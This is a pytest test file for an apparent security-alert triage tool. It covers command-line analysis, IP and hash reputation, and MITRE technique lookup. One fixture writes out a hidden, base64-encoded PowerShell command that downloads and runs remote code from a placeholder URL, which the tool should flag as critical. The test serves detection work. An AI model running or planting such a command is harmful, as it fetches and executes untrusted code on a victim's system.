import base64
import json

from tools import (
    analyze_command_line,
    execute_tool,
    get_mitre_technique,
    host_timeline,
    hash_lookup,
    ip_reputation,
    record_alert,
    RECENT_ALERTS,
)


def _enc(ps: str) -> str:
    return base64.b64encode(ps.encode("utf-16-le")).decode()


def test_decodes_encoded_powershell():
    payload = _enc('IEX (New-Object Net.WebClient).DownloadString("http://x")')
    cmd = f"powershell.exe -nop -w hidden -enc {payload}"
    r = analyze_command_line(cmd)
    assert "DownloadString" in r["decoded_payload"]
    assert r["risk"] == "critical"
    assert any("download-and-execute" in c for c in r["critical_indicators"])
    assert any("IEX" in i for i in r["indicators"])


def test_truncated_sample_payload_is_partially_decoded():
    r = analyze_command_line("powershell.exe -enc SQBFAFgA...")
    assert r["decoded_payload"] == "IEX"
    assert "note" in r


def test_benign_command_is_low_risk():
    assert analyze_command_line("notepad.exe C:\\notes.txt")["risk"] == "low"


def test_ip_reputation():
    assert ip_reputation("10.0.0.5")["reputation"] == "internal"
    assert ip_reputation("203.0.113.66")["reputation"] == "malicious"
    assert ip_reputation("1.2.3.4")["reputation"] == "unknown"
    assert "error" in ip_reputation("not-an-ip")


def test_hash_and_mitre():
    assert hash_lookup("44D88612FEA8A8F36DE82E1278ABB02F")["verdict"] == "malicious"
    assert "error" in hash_lookup("xyz")
    assert get_mitre_technique("t1059.001")["tactic"] == "Execution"
    assert get_mitre_technique("T1110.003")["name"] == "Brute Force"  # parent fallback


def test_related_alerts(sample_alert):
    RECENT_ALERTS.clear()
    other = sample_alert.model_copy(update={"alert_id": "other-1"})
    record_alert(other)
    record_alert(sample_alert)
    r = host_timeline(sample_alert, host=sample_alert.host.name)
    assert r["related_count"] == 1 and r["alerts"][0]["alert_id"] == "other-1"


def test_execute_tool_errors_do_not_raise(sample_alert):
    out, is_error = execute_tool("no_such_tool", {}, sample_alert)
    assert is_error and "error" in json.loads(out)
    out, is_error = execute_tool("ip_reputation", {}, sample_alert)  # missing key
    assert is_error
